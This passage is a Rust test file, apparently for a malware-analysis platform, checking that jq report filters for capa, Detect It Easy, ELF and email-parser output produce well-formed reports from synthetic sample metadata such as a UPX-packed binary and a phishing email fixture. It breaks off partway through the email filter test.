//! Report filters of the shipped tool files: each `tool-configs/<tool>.jq`
//! turns output shaped like the tool's real output into a valid report.

use malbox::report::{Block, CalloutLevel};
use serde_json::json;

use crate::output::{compile_filter, into_report, run_filter};
use crate::tests::tools_dir;

/// The report `tool-configs/<tool>.jq` makes of `output`.
#[track_caller]
fn filtered(tool: &str, output: serde_json::Value) -> malbox::Report {
    let code =
        std::fs::read_to_string(tools_dir().join(format!("{tool}.jq"))).expect("filter file");
    let filter = compile_filter(&code).expect("filter compiles");
    let value = run_filter(&filter, output).expect("one value");
    let report = into_report(value, tool, "0.1.0").expect("valid report");
    check_presentation(&report);
    SECTION_TOPICS.with_borrow_mut(|seen| {
        seen.extend(
            report
                .sections
                .iter()
                .map(|s| (tool.to_owned(), s.id.clone(), s.topic.clone())),
        );
    });
    report
}

thread_local! {
    /// `(tool, section id, topic)` of every section `filtered` produced on this thread.
    static SECTION_TOPICS: std::cell::RefCell<Vec<(String, String, Option<String>)>> =
        const { std::cell::RefCell::new(Vec::new()) };
}

/// The well-known report section topics.
const TOPICS: &[&str] = &[
    "summary",
    "detections",
    "capabilities",
    "structure",
    "imports",
    "code",
    "strings",
    "embedded",
    "packing",
    "metadata",
    "signatures",
    "network",
    "processes",
    "filesystem",
    "registry",
    "memory",
    "behavior",
    "diagnostics",
];

#[test]
fn every_filter_section_has_a_well_known_topic() {
    SECTION_TOPICS.with_borrow_mut(Vec::clear);
    capa_filter_produces_a_report();
    capa_filter_handles_no_matches_and_missing_analysis_details();
    die_filter_produces_a_report();
    elf_filter_produces_a_report();
    email_filter_produces_a_report();
    exiftool_filter_produces_a_report();
    oletools_filter_produces_a_report();
    pdf_filter_produces_a_report();
    upx_filter_produces_a_report();
    yara_filter_produces_a_report();
    pe_filter_produces_a_report();
    floss_filter_produces_a_report();
    suricata_filter_produces_a_report();
    zeek_filter_produces_a_report();
    let seen = SECTION_TOPICS.with_borrow_mut(std::mem::take);
    let tools: std::collections::HashSet<_> = seen.iter().map(|(t, ..)| t.as_str()).collect();
    assert_eq!(tools.len(), 13, "every filter ran: {tools:?}");
    for (tool, id, topic) in &seen {
        assert!(
            topic.as_deref().is_some_and(|t| TOPICS.contains(&t)),
            "{tool} section {id} has topic {topic:?}"
        );
    }
}

/// What the frontend relies on: unique section ids, titles that say what a
/// section holds (a results tab mixes every tool's sections by topic, so a
/// bare "Overview" says nothing), no empty tables, column types it renders,
/// `hex` columns holding `0x…` text, non-empty hex dumps, and `error`
/// callouts (listed as malicious signals) only beside a malicious verdict.
#[track_caller]
fn check_presentation(report: &malbox::Report) {
    let mut ids = std::collections::HashSet::new();
    let malicious = report
        .verdict
        .as_ref()
        .is_some_and(|v| v.classification == malbox::report::Classification::Malicious);
    for s in &report.sections {
        assert!(ids.insert(&s.id), "duplicate section id {}", s.id);
        assert_ne!(s.title, "Overview", "section {} needs a descriptive title", s.id);
        for b in &s.blocks {
            match b {
                Block::Table { columns, rows, .. } => {
                    assert!(!rows.is_empty(), "empty table in section {}", s.id);
                    for c in columns {
                        assert!(
                            [
                                "string", "number", "bool", "datetime", "mono", "hex", "link"
                            ]
                            .contains(&c.r#type.as_str()),
                            "column {} of section {} has unrendered type {}",
                            c.key,
                            s.id,
                            c.r#type
                        );
                        if c.r#type == "hex" {
                            for row in rows {
                                assert!(
                                    row[&c.key].is_string() || row[&c.key].is_null(),
                                    "hex column {} of section {} holds a non-string: {}",
                                    c.key,
                                    s.id,
                                    row[&c.key]
                                );
                            }
                        }
                    }
                }
                Block::Hex { bytes_b64, .. } => {
                    assert!(!bytes_b64.is_empty(), "empty hex dump in section {}", s.id);
                }
                Block::Callout { level, text } => {
                    assert!(!text.is_empty(), "empty callout in section {}", s.id);
                    assert!(
                        *level != CalloutLevel::Error || malicious,
                        "error callout without a malicious verdict in section {}: {text}",
                        s.id
                    );
                }
                _ => {}
            }
        }
    }
}

/// The section `id` of `report`.
#[track_caller]
fn section<'a>(report: &'a malbox::Report, id: &str) -> &'a malbox::report::Section {
    report
        .sections
        .iter()
        .find(|s| s.id == id)
        .unwrap_or_else(|| panic!("no section {id}"))
}

/// Rows of the first table in section `id` of `report`.
#[track_caller]
fn rows<'a>(report: &'a malbox::Report, id: &str) -> &'a [serde_json::Value] {
    section(report, id)
        .blocks
        .iter()
        .find_map(|b| match b {
            Block::Table { rows, .. } => Some(rows.as_slice()),
            _ => None,
        })
        .unwrap_or_else(|| panic!("no table in section {id}"))
}

/// Whether `section` holds a `note` callout containing `needle`.
fn has_note(section: &malbox::report::Section, needle: &str) -> bool {
    section.blocks.iter().any(|b| {
        matches!(b, Block::Callout { level: CalloutLevel::Note, text } if text.contains(needle))
    })
}

/// A capa rule match node: `success` with `feature` or `statement` children.
fn capa_feature(success: bool, feature: serde_json::Value) -> serde_json::Value {
    json!({"success": success, "node": {"type": "feature", "feature": feature}, "children": [], "locations": [], "captures": {}})
}

fn capa_rule(meta: serde_json::Value, matches: serde_json::Value) -> serde_json::Value {
    let mut full = json!({
        "authors": ["analyst@example.com"], "scopes": {"static": "function", "dynamic": "call"},
        "attack": [], "mbc": [], "references": [], "examples": [], "description": "",
        "lib": false, "is_subscope_rule": false, "maec": {}
    });
    full.as_object_mut()
        .unwrap()
        .extend(meta.as_object().unwrap().clone());
    json!({"meta": full, "source": "rule: ...", "matches": matches})
}

#[test]
fn capa_filter_produces_a_report() {
    let at = |value: u64| json!({"type": "absolute", "value": value});
    let shell = json!({"parts": ["Execution", "Command and Scripting Interpreter"], "tactic": "Execution",
        "technique": "Command and Scripting Interpreter", "subtechnique": "", "id": "T1059"});
    let create_process = capa_feature(true, json!({"type": "api", "api": "CreateProcessW"}));
    let capa = json!({
        "meta": {
            "timestamp": "2026-12-05T08:34:26", "version": "9.3.1", "argv": ["--json"], "flavor": "static",
            "sample": {"md5": "m", "sha1": "s1", "sha256": "s256", "path": "/in/k/x.exe"},
            "analysis": {
                "format": "pe", "arch": "i386", "os": "windows", "extractor": "VivisectFeatureExtractor",
                "rules": ["/data/rules"], "base_address": at(0x40_0000),
                "layout": {"functions": [{"address": at(0x40_1000), "matched_basic_blocks": []}]},
                "feature_counts": {"file": 7, "functions": [{"address": at(0x40_1000), "count": 3}]},
                "library_functions": [{"address": at(0x40_2000), "name": "_memcpy"}]
            }
        },
        "rules": {
            "create process": capa_rule(
                json!({"name": "create process", "namespace": "host-interaction/process/create",
                       "attack": [shell], "mbc": [{"parts": [], "objective": "Process", "behavior": "Create Process",
                       "method": "", "id": "C0017"}]}),
                json!([[at(0x40_1000), {"success": true, "node": {"type": "statement", "statement": {"type": "and"}},
                    "locations": [], "captures": {}, "children": [
                        {"success": true, "node": {"type": "statement", "statement": {"type": "or"}},
                         "locations": [], "captures": {}, "children": [
                            create_process,
                            capa_feature(false, json!({"type": "api", "api": "WinExec"}))
                        ]},
                        capa_feature(true, json!({"type": "operand number", "index": 1, "operand_number": 16})),
                        capa_feature(true, json!({"type": "os", "os": "windows"}))
                    ]}]])
            ),
            "run shell": capa_rule(
                json!({"name": "run shell", "namespace": "host-interaction/process/shell",
                       "scopes": {"static": "file", "dynamic": "file"}, "attack": [shell]}),
                json!([[{"type": "no address"}, create_process], [at(0x40_3000), create_process]])
            ),
            "PEB access": capa_rule(json!({"name": "PEB access", "lib": true}), json!([[at(0x40_1010), create_process]])),
            "launcher": capa_rule(
                json!({"name": "launcher", "namespace": "malware-family", "maec": {"malware-category": "launcher"}}),
                json!([[{"type": "no address"}, create_process]])
            )
        }
    });
    let report = filtered("capa", capa);
    assert_eq!(
        report.summary.as_deref(),
        Some("2 capabilities in 2 namespaces, 1 ATT&CK techniques, 1 MBC behaviors")
    );
    assert_eq!(report.ttps.len(), 1);
    assert_eq!(report.ttps[0].id, "T1059");
    assert_eq!(
        report.ttps[0].evidence.as_deref(),
        Some("capa: create process, run shell")
    );
    // Library and classification rules are not capabilities.
    let caps = rows(&report, "capabilities");
    let names: Vec<&str> = caps.iter().map(|r| r["name"].as_str().unwrap()).collect();
    assert_eq!(names, ["create process", "run shell"]);
    assert_eq!(caps[0]["locations"], "0x401000");
    assert_eq!(caps[0]["mbc"], "Process::Create Process [C0017]");
    assert_eq!(caps[1]["locations"], "file, 0x403000");
    assert_eq!(caps[1]["scope"], "file");
    // Evidence is the successful leaves, without global features.
    let matches = rows(&report, "matches");
    assert_eq!(matches.len(), 3);
    assert_eq!(
        matches[0]["evidence"],
        "api: CreateProcessW; operand number[1]: 0x10"
    );
    assert_eq!(rows(&report, "library-rules")[0]["name"], "PEB access");
    assert_eq!(rows(&report, "classification")[0]["value"], "launcher");
    assert_eq!(rows(&report, "library-functions")[0]["address"], "0x402000");
    // The namespace tree is a plain hierarchy; bulky detail starts collapsed.
    assert!(matches!(
        section(&report, "namespaces").blocks[0],
        Block::Tree {
            style: malbox::report::TreeStyle::Plain,
            ..
        }
    ));
    assert!(section(&report, "matches").collapsed && !section(&report, "capabilities").collapsed);
    assert_eq!(
        rows(&report, "rules").len(),
        2,
        "one row per rule without references"
    );
    assert!(
        section(&report, "overview")
            .blocks
            .iter()
            .any(|b| matches!(b, Block::Callout { level: CalloutLevel::Warn, text } if text.contains("launcher")))
    );
    let raw = report.raw.expect("raw metadata");
    assert_eq!(raw["sample"]["sha256"], "s256");
    assert!(raw["analysis"].get("layout").is_none());
}

#[test]
fn capa_filter_handles_no_matches_and_missing_analysis_details() {
    let report = filtered(
        "capa",
        json!({"meta": {"version": "9.3.1", "flavor": "static", "analysis": {"format": "elf"}}, "rules": {}}),
    );
    assert_eq!(
        report.summary.as_deref(),
        Some("0 capabilities in 0 namespaces, 0 ATT&CK techniques, 0 MBC behaviors")
    );
    assert!(report.ttps.is_empty());
    let ids: Vec<&str> = report.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["overview"]);
}

#[test]
fn die_filter_produces_a_report() {
    // Shaped like the die-scan wrapper's output on a UPX-packed, signed PE32.
    let die = json!({
        "version": "4.0.0",
        "scan": {"detects": [
            {"filetype": "MSDOS", "info": "", "offset": "0", "parentfilepart": "Header", "size": "288256",
             "values": [{"info": "8086, 16-bit", "name": "MS-DOS", "string": "Operation system: MS-DOS [8086, 16-bit]",
                         "type": "operation system", "version": ""}]},
            {"filetype": "PE32", "info": "", "offset": "0", "parentfilepart": "Header", "size": "288256",
             "values": [
                {"info": "", "name": "Microsoft Linker", "string": "Linker: Microsoft Linker (6.00.8047)",
                 "type": "linker", "version": "6.00.8047"},
                {"info": "NRV, brute", "name": "UPX", "string": "Packer: UPX (4.24) [NRV, brute]",
                 "type": "packer", "version": "4.24"},
                {"info": "EntryPoint + Sections like UPX", "name": "Generic",
                 "string": "(Heur) Packer: Generic [EntryPoint + Sections like UPX]", "type": "~packer", "version": ""},
                {"filetype": "Binary", "info": "", "offset": "287744", "parentfilepart": "Overlay", "size": "512",
                 "values": [{"info": "PKCS #7", "name": "WinAuth", "string": "Certificate: WinAuth (2.0) [PKCS #7]",
                             "type": "Certificate", "version": "2.0"}]}
             ]}
        ]},
        "messages": [
            {"level": "info", "source": "HEUR/About", "text": "Generic Heuristic Analysis by DosX (@DosX_dev)"},
            {"level": "info", "source": "HEUR", "text": "Scanning for packers and cryptors..."},
            {"level": "info", "source": "HEUR/Any", "text": "UPX-like section layout detected"}
        ],
        "entropy": {
            "records": [
                {"entropy": 2.772147769585434, "name": "Header", "offset": 0, "size": 1024, "status": "not packed"},
                {"entropy": 7.918429434861829, "name": "Section (2) [\"UPX1\"]", "offset": 1024, "size": 284672, "status": "packed"}
            ],
            "status": "packed",
            "total": 7.91013208556188
        },
        "info": {"Architecture": "I386", "Endianness": "LE", "File name": "/in/k/upx.exe", "File type": "PE32",
                 "Mode": "32-bit", "Type": "Console"},
        "format_check": [{"level": "warning", "code": "0002", "text": "OptionalHeader.CheckSum: Corrupted data: 00000000"}],
        "warnings": []
    });
    let report = filtered("die", die);
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "PE32 (I386, 32-bit): 5 detections; packed/protected: UPX 4.24 (packer); \
             heuristic: Generic packer; entropy 7.91 (packed)"
        )
    );
    let overview = section(&report, "overview");
    // A signature packer hit is notable; heuristic hits stay in the table.
    assert!(matches!(
        &overview.blocks[0],
        Block::Callout { level: CalloutLevel::Info, text } if text == "Packer: UPX (4.24) [NRV, brute]"
    ));
    let Block::Kv { pairs } = &overview.blocks[1] else {
        panic!("overview kv");
    };
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Endianness" && p.value == "LE")
    );
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Packers/protectors" && p.value == "Generic (heuristic), UPX 4.24")
    );
    assert!(
        !pairs.iter().any(|p| p.value.starts_with("/in/")),
        "container path dropped"
    );

    let detections = rows(&report, "detections");
    assert_eq!(detections.len(), 5);
    assert!(detections.contains(&json!({
        "type": "packer", "name": "UPX", "version": "4.24", "info": "NRV, brute", "heuristic": false,
        "filetype": "PE32", "part": "Header", "parents": "", "offset": "0x0", "size": 288256
    })));
    assert!(
        detections
            .iter()
            .any(|r| r["type"] == "packer" && r["name"] == "Generic" && r["heuristic"] == true)
    );
    assert!(detections.iter().any(|r| r["name"] == "WinAuth"
        && r["part"] == "Overlay"
        && r["parents"] == "PE32"
        && r["offset"] == "0x46400"));

    let entropy = rows(&report, "entropy");
    assert_eq!(
        entropy[1],
        json!({"name": "Section (2) [\"UPX1\"]", "offset": "0x400", "size": 284672,
                                  "entropy": 7.9184, "status": "packed"})
    );
    let messages = rows(&report, "heuristics");
    assert_eq!(messages.len(), 1, "progress lines are dropped");
    assert_eq!(messages[0]["text"], "UPX-like section layout detected");
    assert_eq!(rows(&report, "format-check")[0]["code"], "0002");

    // Only signature-based packer hits become indicators; no verdict.
    assert_eq!(report.indicators.len(), 1);
    assert_eq!(report.indicators[0].kind.as_str(), "detection.signature");
    assert_eq!(report.indicators[0].value, "packer: UPX");
    assert!(report.verdict.is_none());

    // Secondary diec runs failed: entropy/info are null, nothing detected.
    let report = filtered(
        "die",
        json!({
            "version": "4.0.0",
            "scan": {"detects": [{"filetype": "Binary", "info": "", "offset": "0", "parentfilepart": "Header",
                                  "size": "16", "values": [{"info": "", "name": "Unknown", "string": "Unknown: Unknown",
                                                            "type": "Unknown", "version": ""}]}]},
            "messages": [],
            "entropy": null,
            "info": null,
            "format_check": [],
            "warnings": ["entropy: invalid JSON from diec: Expecting value: line 1 column 1 (char 0)"]
        }),
    );
    assert_eq!(report.summary.as_deref(), Some("Binary: 0 detections"));
    assert_eq!(report.sections.len(), 1, "only the overview");
    // Scan problems are a note, not a signal.
    assert!(has_note(
        &report.sections[0],
        "entropy: invalid JSON from diec"
    ));
    assert!(report.indicators.is_empty());
}

#[test]
fn elf_filter_produces_a_report() {
    let seg = |index: u32, kind: &str, flags: &str, x: bool, w: bool| {
        json!({"index": index, "type": kind, "flags": flags, "readable": true, "writable": w, "executable": x,
               "offset": "0x0", "virtual_address": "0x0", "physical_address": "0x0", "file_size": 4096,
               "memory_size": 4096, "alignment": "0x1000", "sections": [".text", ".data"], "entropy": 7.91})
    };
    let elf = json!({
        "tool": {"name": "elf-report", "lief_version": "1.0.0"},
        "file": {"name": "libevil.so.1", "size": 9000, "md5": "m", "sha1": "s1", "sha256": "s256", "entropy": 7.5},
        "header": {"class": "ELF64", "endianness": "little", "os_abi": "SYSTEMV", "abi_version": 0,
                   "identity_version": "CURRENT", "file_type": "DYN", "machine": "X86_64",
                   "object_file_version": "CURRENT", "entry_point": "0x1310", "flags": "0x0", "flags_list": [],
                   "header_size": 64, "program_header_offset": "0x40", "program_header_entry_size": 56,
                   "program_header_count": 2, "section_header_offset": "0x2000", "section_header_entry_size": 64,
                   "section_header_count": 1, "section_name_table_index": 0},
        "interpreter": null,
        "soname": "libevil.so.1",
        "libraries": ["libc.so.6"],
        "rpath": [],
        "runpath": ["$ORIGIN/lib"],
        "segments": [seg(0, "LOAD", "RWX", true, true), seg(1, "GNU_STACK", "RW-", false, true)],
        "sections": [{"index": 1, "name": ".text", "type": "PROGBITS", "flags": "AX",
                      "flags_list": ["ALLOC", "EXECINSTR"], "address": "0x1000", "offset": "0x1000", "size": 624,
                      "entry_size": 0, "alignment": 16, "link": 0, "info": 0, "entropy": 7.91}],
        "dynamic": [{"tag": "NEEDED", "value": "0x24d", "detail": "libc.so.6"},
                    {"tag": "INIT", "value": "0x33c", "detail": null}],
        "version_requirements": [{"library": "libc.so.6", "versions": ["GLIBC_2.34", "GLIBC_2.2.5"]}],
        "version_definitions": [],
        "dynamic_symbols_total": 3,
        "dynamic_symbols": [
            {"name": "getenv", "type": "FUNC", "binding": "GLOBAL", "visibility": "DEFAULT", "section": "UNDEF",
             "section_index": 0, "value": "0x0", "size": 0, "imported": true, "exported": false,
             "version": "GLIBC_2.2.5"},
            {"name": "_ZN4evil3runEv", "type": "FUNC", "binding": "GLOBAL", "visibility": "DEFAULT",
             "section": ".text", "section_index": 1, "value": "0x1310", "size": 42, "imported": false,
             "exported": true, "version": null, "demangled": "evil::run()"},
            {"name": "__gmon_start__", "type": "NOTYPE", "binding": "WEAK", "visibility": "DEFAULT",
             "section": "UNDEF", "section_index": 0, "value": "0x0", "size": 0, "imported": false,
             "exported": false, "version": null}
        ],
        "static_symbols_total": 0,
        "static_symbols": [],
        "notes": [{"name": "GNU", "type": "GNU_BUILD_ID", "original_type": "0x3", "size": 20,
                   "description_hex": "f7347e45", "decoded": "f7347e45"}],
        "relocations_total": 47,
        "relocations": [{"purpose": "PLTGOT", "type": "X86_64_JUMP_SLOT", "encoding": "RELA", "count": 38},
                        {"purpose": "DYNAMIC", "type": "X86_64_GLOB_DAT", "encoding": "RELA", "count": 9}],
        "init_array": [{"address": "0x13f0", "symbol": "frame_dummy"}],
        "init": {"address": "0x33c", "symbol": null},
        "security": {"pie": false, "nx": true, "relro": "partial", "bind_now": false, "stack_canary": false,
                     "canary_symbols": [], "fortify": null, "fortified_functions": [], "stripped": true,
                     "linking": "dynamic", "executable_stack": "no", "text_relocations": false, "rpath": [],
                     "runpath": ["$ORIGIN/lib"], "cet_ibt": false, "cet_shstk": false},
        "packer": {"upx_marker": true, "upx_marker_offsets": ["0xec", "0x2000"], "upx_sections": [],
                   "upx_info": "$Info: This file is packed with the UPX executable packer http://upx.sf.net $",
                   "upx_version": "4.24",
                   "upx_pack_header": {"offset": "0x2000", "version": 14, "format": "linux/amd64",
                                       "method": "NRV2E_LE32", "level": 7, "uncompressed_size": 20000,
                                       "compressed_size": 8000, "original_file_size": 20000, "filter": "0x49"},
                   "packer": "UPX"},
        "overlay": {"offset": "0x2200", "size": 767, "entropy": 6.92},
        "anomalies": [
            {"severity": "low", "id": "stripped", "description": "stripped"},
            {"severity": "medium", "id": "overlay", "description": "767 bytes of overlay"},
            {"severity": "high", "id": "rwx_segment", "description": "Segment 0 (LOAD) is writable and executable (RWX)"}
        ],
        "warnings": [],
        "entry_point_bytes": {"address": "0x1310", "offset": "0x1310", "size": 4, "bytes_b64": "8w8e+g=="},
        "overlay_bytes": {"offset": "0x2200", "size": 3, "bytes_b64": "AAEC"}
    });
    let report = filtered("elf", elf);
    // Entry point and overlay bytes are hex dumps at their file offsets.
    let offsets: Vec<u64> = section(&report, "raw-bytes")
        .blocks
        .iter()
        .filter_map(|b| match b {
            Block::Hex { offset, .. } => Some(*offset),
            _ => None,
        })
        .collect();
    assert_eq!(offsets, [0x1310, 0x2200]);
    assert!(section(&report, "relocations").collapsed);
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "ELF64 X86_64 DYN (shared object), dynamic, 1 library, 1 import, 1 export, 3 anomalies; packed with UPX"
        )
    );
    assert!(report.verdict.is_none());
    assert_eq!(report.indicators.len(), 1);
    assert_eq!(report.indicators[0].kind.to_string(), "file.name");
    assert_eq!(report.indicators[0].value, "libevil.so.1");

    let overview = section(&report, "overview");
    assert_eq!(report.sections[0].id, "overview");
    let Block::Kv { pairs } = &overview.blocks[0] else {
        panic!("overview starts with kv");
    };
    let kv = |key: &str| {
        pairs
            .iter()
            .find(|p| p.key == key)
            .map(|p| p.value.as_str())
    };
    assert_eq!(kv("RELRO"), Some("partial"));
    assert_eq!(kv("FORTIFY"), Some("unknown"));
    assert_eq!(kv("Build ID"), Some("f7347e45"));
    assert_eq!(kv("Packer"), Some("UPX"));
    assert_eq!(kv("Overlay"), Some("767 bytes at 0x2200 (entropy 6.92)"));
    assert!(kv("Interpreter").is_none());
    let callouts: Vec<_> = overview
        .blocks
        .iter()
        .filter_map(|b| match b {
            Block::Callout { level, text } => Some((*level, text.as_str())),
            _ => None,
        })
        .collect();
    // High anomalies are suspicious, medium ones notable.
    assert_eq!(
        callouts,
        [
            (
                CalloutLevel::Warn,
                "Segment 0 (LOAD) is writable and executable (RWX)"
            ),
            (CalloutLevel::Info, "767 bytes of overlay"),
        ]
    );
    // Anomaly table sorted by severity.
    let anomalies = rows(&report, "overview");
    assert_eq!(anomalies[0]["id"], "rwx_segment");
    assert_eq!(anomalies[2]["id"], "stripped");

    assert_eq!(rows(&report, "segments")[0]["sections"], ".text .data");
    assert_eq!(rows(&report, "sections")[0]["flags"], "AX");
    assert_eq!(rows(&report, "dynamic")[1]["detail"], "");
    assert_eq!(
        rows(&report, "libraries"),
        [json!({"library": "libc.so.6", "needed": "yes", "versions": "GLIBC_2.34, GLIBC_2.2.5"})]
    );
    assert_eq!(rows(&report, "imported-symbols")[0]["name"], "getenv");
    assert_eq!(
        rows(&report, "exported-symbols")[0]["demangled"],
        "evil::run()"
    );
    assert_eq!(
        rows(&report, "other-dynamic-symbols")[0]["name"],
        "__gmon_start__"
    );
    assert!(report.sections.iter().all(|s| s.id != "static-symbols"));
    assert_eq!(rows(&report, "notes")[0]["decoded"], "f7347e45");
    assert_eq!(rows(&report, "relocations")[0]["count"], 38);
    assert_eq!(
        rows(&report, "init-fini"),
        [
            json!({"kind": "init_array", "index": 0, "address": "0x13f0", "symbol": "frame_dummy"}),
            json!({"kind": "init", "index": 0, "address": "0x33c", "symbol": ""}),
        ]
    );
    let Block::Kv { pairs } = &section(&report, "packer").blocks[0] else {
        panic!("packer kv");
    };
    assert!(
        pairs
            .iter()
            .any(|p| p.key == "Original file size" && p.value == "20000 bytes")
    );

    let raw = report.raw.expect("raw");
    assert_eq!(raw["security"]["relro"], "partial");
    assert!(raw.get("dynamic_symbols").is_none());
    assert!(raw.get("sections").is_none());

    // A section-less static binary: optional parts null or absent, nothing found.
    let bare = filtered(
        "elf",
        json!({
            "tool": {"name": "elf-report", "lief_version": "1.0.0"},
            "file": {"name": "a.out", "size": 4096, "md5": "m", "sha1": "s1", "sha256": "s256", "entropy": 3.1},
            "header": {"class": "ELF32", "endianness": "big", "os_abi": "SYSTEMV", "abi_version": 0,
                       "identity_version": "CURRENT", "file_type": "EXEC", "machine": "MIPS",
                       "object_file_version": "CURRENT", "entry_point": "0x400100", "flags": "0x70001007",
                       "flags_list": ["NOREORDER", "PIC", "CPIC"], "header_size": 52,
                       "program_header_offset": "0x34", "program_header_entry_size": 32,
                       "program_header_count": 1, "section_header_offset": "0x0", "section_header_entry_size": 0,
                       "section_header_count": 0, "section_name_table_index": 0},
            "interpreter": null,
            "soname": null,
            "libraries": [],
            "rpath": [],
            "runpath": [],
            "segments": [{"index": 0, "type": "LOAD", "flags": "R-X", "readable": true, "writable": false,
                          "executable": true, "offset": "0x0", "virtual_address": "0x400000",
                          "physical_address": "0x400000", "file_size": 4096, "memory_size": 4096,
                          "alignment": "0x1000", "sections": [], "entropy": 3.1}],
            "sections": [],
            "dynamic": [],
            "version_requirements": [],
            "version_definitions": [],
            "dynamic_symbols_total": 0,
            "dynamic_symbols": [],
            "static_symbols_total": 0,
            "static_symbols": [],
            "notes": [],
            "relocations_total": 0,
            "relocations": [],
            "security": {"pie": false, "nx": false, "relro": "none", "bind_now": false, "stack_canary": null,
                         "canary_symbols": [], "fortify": null, "fortified_functions": [], "stripped": true,
                         "linking": "static", "executable_stack": "missing", "text_relocations": false,
                         "rpath": [], "runpath": [], "cet_ibt": false, "cet_shstk": false},
            "packer": {"upx_marker": false, "upx_marker_offsets": [], "upx_sections": [], "upx_info": null,
                       "upx_version": null, "upx_pack_header": null, "packer": null},
            "overlay": null,
            "anomalies": [{"severity": "medium", "id": "no_section_headers", "description": "No section header table"}],
            "warnings": ["static symbols: bad table"]
        }),
    );
    assert_eq!(
        bare.summary.as_deref(),
        Some("ELF32 MIPS EXEC, static, 0 libraries, 0 imports, 0 exports, 1 anomaly")
    );
    assert!(bare.indicators.is_empty());
    let ids: Vec<_> = bare.sections.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["overview", "header", "segments"]);
    let Block::Kv { pairs } = &bare.sections[0].blocks[0] else {
        panic!("overview starts with kv");
    };
    let kv = |key: &str| {
        pairs
            .iter()
            .find(|p| p.key == key)
            .map(|p| p.value.as_str())
    };
    assert_eq!(kv("Stack canary"), Some("unknown"));
    assert_eq!(kv("Packer"), Some("none detected"));
    assert!(kv("Overlay").is_none() && kv("Build ID").is_none() && kv("SONAME").is_none());
    assert!(has_note(
        &bare.sections[0],
        "Parser warning: static symbols: bad table"
    ));
}

#[test]
fn email_filter_produces_a_report() {
    // Built in pieces: one json! literal this size exceeds the macro recursion limit.
    let received = json!([
        {"from": ["mail.badhost.example"], "from_ip": ["203.0.113.7"], "by": ["relay.example"], "with": "esmtp",
         "for": [], "id": "", "date": "2026-10-05T07:12:41+00:00", "src": "from mail.badhost.example", "warning": [],
         "hop": 1, "delay_seconds": null},
        {"from": ["relay.example"], "from_ip": ["2001:db8::25"], "by": ["mx.example.org"], "with": "esmtps",
         "for": ["victim@example.org"], "id": "", "date": "2026-10-05T07:12:44+00:00", "src": "from relay.example",
         "warning": [], "hop": 2, "delay_seconds": 3}
    ]);
    let authentication = json!({
        "summary": {"spf": ["fail"], "dkim": ["none"], "dmarc": ["fail"]},
        "results": [
            {"source": "Authentication-Results", "authserv_id": "mx.example.org", "method": "spf", "result": "fail",
             "domain": "pay-secure.example", "properties": {"smtp.mailfrom": "billing@pay-secure.example"}},
            {"source": "Received-SPF", "authserv_id": "mx.example.org", "method": "spf", "result": "fail",
             "domain": "pay-secure.example", "comment": "not permitted", "properties": {"client-ip": "203.0.113.7"}}
        ],
        "dkim_signatures": [{"v": "1", "a": "rsa-sha256", "d": "pay-secure.example", "s": "sel1",
                             "headers": "from:to", "body_hash": "47DEQ="}],
        "arc_seals": 0
    });
    let bodies = json!([
        {"index": 1, "content_type": "text/plain", "charset": "utf-8", "transfer_encoding": "7bit",
         "disposition": "", "sha256": "bb".repeat(32), "size": 40000, "chars": 40000, "truncated": true,
         "content": "Pay at https://pay-secure.example/collect", "urls": ["https://pay-secure.example/collect"],
         "unc": [], "emails": ["help@collect.example"], "domains": ["pay-secure.example"], "ips": ["192.0.2.77"]},
        {"index": 2, "content_type": "text/html", "charset": "utf-8", "transfer_encoding": "", "disposition": "",
         "sha256": "cc".repeat(32), "size": 60, "chars": 60, "truncated": false,
         "content": "<a href=\"https://pay-secure.example/collect\">pay</a>",
         "urls": ["https://pay-secure.example/collect"], "unc": [], "emails": [], "domains": ["pay-secure.example"],
         "ips": []}
    ]);
    let attachments = json!([
        {"index": 1, "filename": "invoice.pdf.exe", "saved_as": "invoice.pdf.exe", "size": 256, "extension": "exe",
         "mime_type": "PE32 executable", "mime_type_short": "application/vnd.microsoft.portable-executable",
         "content_type": "application/octet-stream", "content_disposition": "attachment; filename=\"invoice.pdf.exe\"",
         "content_id": "", "md5": "00a2", "sha1": "8836", "sha256": "eef5".repeat(16), "sha512": "6211",
         "anomalies": ["filename-double-extension"], "executable": true, "archive": false, "double_extension": true}
    ]);
    let doc = json!({
        "tool": "eml_parser", "version": "4.7.2", "size": 2935, "sha256": "aa".repeat(32),
        "subject": "Invoice 4711", "from": "billing@pay-secure.example", "from_name": "service@paypal.com",
        "date": "2026-10-05T07:12:40+00:00", "message_id": "<abc@pay-secure.example>", "in_reply_to": "",
        "x_mailer": "Outlook 16.0", "user_agent": "", "x_originating_ip": "",
        "addresses": {
            "from": [{"name": "service@paypal.com", "address": "billing@pay-secure.example"}],
            "sender": [],
            "reply-to": [{"name": "", "address": "support@collect.example"}],
            "return-path": [{"name": "", "address": "bounce@bulk.example"}],
            "to": [{"name": "", "address": "victim@example.org"}],
            "cc": [], "bcc": [], "delivered-to": []
        },
        "headers": [
            {"index": 1, "name": "Received", "value": "from mail.badhost.example ..."},
            {"index": 2, "name": "From", "value": "\"service@paypal.com\" <billing@pay-secure.example>"}
        ],
        "received": received,
        "received_ips": ["2001:db8::25", "203.0.113.7"],
        "received_domains": ["mail.badhost.example", "mx.example.org", "relay.example"],
        "received_for": ["victim@example.org"],
        "authentication": authentication,
        "bodies": bodies,
        "attachments": attachments,
        "heuristics": [
            {"id": "reply-to-mismatch", "severity": "warn", "description": "Reply-To domain differs"},
            {"id": "spf-fail", "severity": "error", "description": "SPF did not pass: spf=fail"},
            {"id": "executable-attachment", "severity": "error", "description": "Executable attachment invoice.pdf.exe"}
        ],
        "defects": [],
        "warnings": []
    });
    let report = filtered("email", doc.clone());
    assert_eq!(
        report.summary.as_deref(),
        Some(
            "\"Invoice 4711\", from billing@pay-secure.example, 2 hops, 1 attachment, 1 URL, 3 heuristics"
        )
    );
    // Auth failure + executable attachment is the one combination that yields a verdict.
    let verdict = report.verdict.as_ref().expect("verdict");
    assert_eq!(
        verdict.classification,
        malbox::report::Classification::Suspicious
    );

    let overview = section(&report, "overview");
    let callouts: Vec<_> = overview
        .blocks
        .iter()
        .filter_map(|b| match b {
            Block::Callout { level, text } => Some((*level, text.as_str())),
            _ => None,
        })
        .collect();
    // Wrapper "error" heuristics are suspicious signals, "warn" ones notable.
